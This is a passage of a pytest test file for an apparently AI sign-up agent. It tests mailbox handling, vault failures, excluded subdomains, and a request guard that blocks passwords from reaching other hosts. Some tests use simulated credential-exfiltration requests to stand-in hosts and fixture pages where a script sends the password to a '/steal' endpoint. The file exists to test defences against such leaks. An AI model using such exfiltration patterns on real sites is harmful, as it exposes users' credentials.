    FakeImap.messages, FakeImap.logins, FakeImap.fail = {7: mime("old", "old", "<p>old</p>")}, [], ""
    FakeImap.uidnext, FakeImap.searches = 12, []
    monkeypatch.setattr(signup.OwnMailbox, "imap_factory", FakeImap)
    p = signup.provider_for("own", tor=False, remember=lambda value, kind: None)
    box = p.create(None)
    assert box.since == "11" and FakeImap.searches == []
    FakeImap.uidnext = None
    assert p.create(None).since == "7" and FakeImap.searches == ["*"]
    FakeImap.fail = "search"
    with pytest.raises(signup.MailboxError, match="failed a UID SEARCH.*Fix:"):
        p.list_ids(None, box)
    FakeImap.fail = "fetch"
    with pytest.raises(signup.MailboxError, match="failed a UID FETCH.*Fix:"):
        p.read(None, box, "7")


def test_a_vault_that_cannot_be_updated_after_the_submit_is_said():
    """F8, probe 8: the outcome's vault mark could not be written: the reason says so, and the user is told."""
    from scout import redact

    class Flaky:
        fail = False

        def add(self, e, replace=False):
            if Flaky.fail:
                raise v.VaultError("the vault file is locked by another process")

        def remove(self, site):
            pass
    entry = v.Entry(site="shop.example", domains=("shop.example",), username="u@mailbox.example", password="FAKE-pw")
    s = signup.SignUp(None, entry, approve=lambda a: True, provider=None, tor=False, secrets=redact.Secrets(),
                      guard=None, register=signup.Register(), store=Flaky(), task_id="t1", terms_ok=False)
    Flaky.fail = True
    assert s._save_entry() is False and "locked" in s.vault_problem
    Flaky.fail = False
    assert s._save_entry() is True and s.vault_problem is None           # reset at the start of each write
    Flaky.fail = True
    r = signup.Result(True, "confirmed", "the confirmation link was accepted", signup.NEXT_SIGNED, submitted=True)
    s._settle(r)
    assert "could not be updated" in r.reason and "still says pending" in r.reason and r.notes
    assert r.entry == "shop.example" and register()["shop.example"]["outcome"] == "confirmed"


# -- the last fixes (N1-N4) ---------------------------------------------------------------------------------------

def test_the_own_mailbox_password_is_guarded_on_its_own_domains_never_by_the_site_signed_up_on(site, fills,
                                                                                               monkeypatch):
    """N1: the user's own mailbox's password goes to the mailbox entry's own request guard (on the browser), never
    into the guard of the site being signed up on (which would block it everywhere but there, the mailbox's own
    site included, and allow it to the shop)."""
    monkeypatch.setenv("SCOUT_SIGNUP_MAILBOX", "own")
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-own-pw-41", mail={"imap": "imap.mail.example.org"}))
    seen: dict = {}

    def stopped(self):                       # the browser steps are not needed: the guards are made by now
        seen["shop"], seen["all"] = self.guard, list(self.r.guards)
        return signup.Result(False, "failed", "stopped by the test", "report it")
    monkeypatch.setattr(signup.SignUp, "run", stopped)
    task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    shop = seen["shop"]
    [mail] = [g for g in seen["all"] if g.site == "mail"]
    body = "user=me%40mail.example.org&password=FAKE-own-pw-41"
    assert not mail.judge("https://mail.example.org/login", {}, body)          # its own site may have it
    assert mail.judge("https://shop.example/collect", {}, body)                # nowhere else
    assert mail.judge(url(site, "/collect"), {}, body)                         # the shop included
    assert not shop.carries("FAKE-own-pw-41")                                  # the shop's guard never got it
    assert not shop.judge("https://mail.example.org/login", {}, body)


def test_a_resumed_task_guards_the_own_mailbox_password_on_its_own_domains(tmp_path, monkeypatch):
    """N1, on resume: the account's guard gets the account's secrets, the mailbox's guard the mailbox's."""
    from test_phase1 import FakeLLM, call, mock_client
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", "accounts.shop.example")
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-own-pw-77", mail={"imap": "imap.mail.example.org"}))
    v.Vault().add(v.Entry(site="shop.example", domains=("shop.example",), username="me@mail.example.org",
                          password="FAKE-made-pw-88", signup="pending",
                          mail={"provider": "own", "address": "me@mail.example.org", "entry": "mail", "since": "7"}))
    rec = TaskRecord.create("Make an account on the shop site.", tor=False)
    rec.state["sign_ups"] = [{"site": "shop.example", "entry": "shop.example", "outcome": "unconfirmed",
                              "reason": "no message came", "submitted": True}]
    rec.status = "paused"
    rec.save()
    s = scout.agent.Scout(TaskRecord.load(rec.id), llm=FakeLLM([[call("finish", report="[done]")]]),
                          client_factory=mock_client, verify=False)
    s.run()
    shop, mail = s._guards["shop.example"], s._guards["mail"]
    assert shop.carries("FAKE-made-pw-88") and not shop.carries("FAKE-own-pw-77")
    assert not mail.judge("https://mail.example.org/login", {}, "p=FAKE-own-pw-77")
    assert mail.judge("https://shop.example/x", {}, "p=FAKE-own-pw-77")
    assert shop.judge("https://accounts.shop.example/x", {}, "p=FAKE-made-pw-88")   # N2d: excluded, on resume too


def test_an_excluded_subdomain_is_never_reached_after_the_checks(site, fills, monkeypatch):
    """N2a: the page opened again in the site profile redirects to an excluded subdomain (with a CAPTCHA there):
    refused as excluded before the CAPTCHA and the form are looked at; nothing is typed, no mailbox made."""
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", EXCLUDED_HOST)
    rec = task([("browser_open", {"url": url(site, "/signup-moves")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and f"{EXCLUDED_HOST} is excluded" in out["reason"], out
    assert [h["gate"] for h in rec.denial_hints] == ["signup-excluded"]
    assert rec.handoffs == [] and fills == [] and Site.posts == [] and Mail.accounts == {}
    assert signup.clean_failure(register()["shop.localhost"])


def test_a_hidden_submit_button_to_an_excluded_subdomain_is_refused_before_typing(site, fills, monkeypatch):
    """N2b: every submitter of the form (hidden or not) is checked against the exclude list at the moment of use."""
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", EXCLUDED_HOST)
    rec = task([("browser_open", {"url": url(site, "/signup-hidden-sub")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and f"{EXCLUDED_HOST} is excluded" in out["reason"], out
    assert "signup-excluded" in [h["gate"] for h in rec.denial_hints]
    assert fills == [] and Site.posts == [] and Site.excluded == [] and Site.users == {}


def test_a_confirmation_link_on_an_excluded_subdomain_is_never_chosen():
    """N2c: confirmation_link skips links on excluded hosts (and their subdomains)."""
    d, x = ("shop.example",), ("accounts.shop.example",)
    m = M(page='<a href="https://accounts.shop.example/confirm?t=Ab12Cd34Ef56">Confirm your account</a>')
    assert signup.confirmation_link(m, d) is not None
    assert signup.confirmation_link(m, d, x) is None
    sub = M(page='<a href="https://eu.accounts.shop.example/confirm?t=1">Confirm</a> '
                 '<a href="https://shop.example/activate?t=2">Activate</a>')
    assert signup.confirmation_link(sub, d, x) == "https://shop.example/activate?t=2"


@pytest.mark.parametrize("path,outcome,why", [
    ("/signup-acclink", "unconfirmed", "none held a confirmation link"),       # the mail's link is on it
    ("/signup-confirm-hop", "unconfirmed", "led to an excluded site"),        # the link redirects to it
    ("/signup-after-hop", "failed", "after the submit the page moved to an excluded site"),
])
def test_an_excluded_subdomain_reached_by_link_or_redirect_is_never_a_confirmation(site, fills, monkeypatch, path,
                                                                                    outcome, why):
    """N2c: a confirmation link on an excluded subdomain is never opened; a link, or the page after the submit,
    that redirects there is never taken as a confirmation."""
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", EXCLUDED_HOST)
    rec = task([("browser_open", {"url": url(site, path)}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False
    done = rec.state["sign_ups"][-1]
    assert done["outcome"] == outcome and why in done["reason"], done
    assert register()["shop.localhost"]["outcome"] == outcome
    assert not any(e.startswith("GET /confirm") for e in Site.excluded)       # the link there is never opened
    if path != "/signup-acclink":
        assert "signup-excluded" in [h["gate"] for h in rec.denial_hints]


@pytest.mark.parametrize("path", ["/signup-leak-acc", "/signup-307"])
def test_the_new_password_never_reaches_an_excluded_subdomain(site, fills, monkeypatch, path):
    """N2d: the request guard treats an excluded subdomain as another site: a script sending the password there,
    or a 307 that sends the form's body there again, is aborted."""
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", EXCLUDED_HOST)
    rec = task([("browser_open", {"url": url(site, path)}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and "another site" in out["reason"], out
    assert "signup-domain" in [h["gate"] for h in rec.denial_hints]
    assert not any(e.startswith("POST") for e in Site.excluded), Site.excluded
    assert all(e.endswith("p=") for e in Site.excluded if "/steal" in e), "the password reached the excluded host"


def test_the_request_guard_treats_excluded_hosts_as_other_sites():
    """N2d: judge and judge_socket."""
    g = signin.RequestGuard("shop.example", ("shop.example",), excluded=("accounts.shop.example",))
    g.add("FAKE-pw-31", "password")
    assert not g.judge("https://www.shop.example/x", {}, "p=FAKE-pw-31")
    assert g.judge("https://accounts.shop.example/x", {}, "p=FAKE-pw-31")
    assert g.judge("https://eu.accounts.shop.example/x?p=FAKE-pw-31", {}, "")
    assert not g.judge("https://accounts.shop.example/x", {}, "nothing secret")
    assert g.judge_socket("wss://accounts.shop.example/s?p=FAKE-pw-31")
    assert not g.judge_socket("wss://shop.example/s?p=FAKE-pw-31")
    assert signin.RequestGuard("s", ("shop.example",)).excluded == ()          # S3's guards: unchanged


def test_the_own_mailbox_reads_an_empty_inbox_without_searching(monkeypatch):
    """N4: the SELECT's message count says the INBOX is empty: no `UID SEARCH *` (an error on some servers)."""
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-mail-pw-1", mail={"imap": "imap.mail.example.org"}))
    FakeImap.messages, FakeImap.logins, FakeImap.fail = {}, [], ""
    FakeImap.uidnext, FakeImap.searches = None, []
    monkeypatch.setattr(signup.OwnMailbox, "imap_factory", FakeImap)
    p = signup.provider_for("own", tor=False, remember=lambda value, kind: None)
    assert p.create(None).since == "0" and FakeImap.searches == []
    FakeImap.messages = {3: mime("old", "old", "<p>old</p>")}
    assert p.create(None).since == "3" and FakeImap.searches == ["*"]


def test_the_own_mailbox_blocks_its_siblings_without_pointing_to_sign_in(monkeypatch):
    """Kept as decided: the user's own mailbox's entry blocks a sign-up on a site that shares its registrable
    domain (fail safe); the refusal says why and never suggests sign_in there. On the mailbox's own site, the
    refusal still says use sign_in. Platform subdomains under a hosting suffix are separate sites (N4, docs)."""
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-mail-pw-1", mail={"imap": "imap.mail.example.org"}))
    r = check("https://forum.example.org/join", "forum.example.org")[1]
    assert r.gate == "signup-once" and "your own mailbox" in r.reason and "mail.example.org" in r.reason
    assert "sign_in" not in r.reason and "sign_in" not in r.next
    own = check("https://mail.example.org/join", "mail.example.org")[1]
    assert own.gate == "signup-once" and "use sign_in" in own.reason
    assert not signup.same_site("alice.blogspot.com", "bob.blogspot.com")
    assert signup.same_site("www.example.org", "forum.example.org")
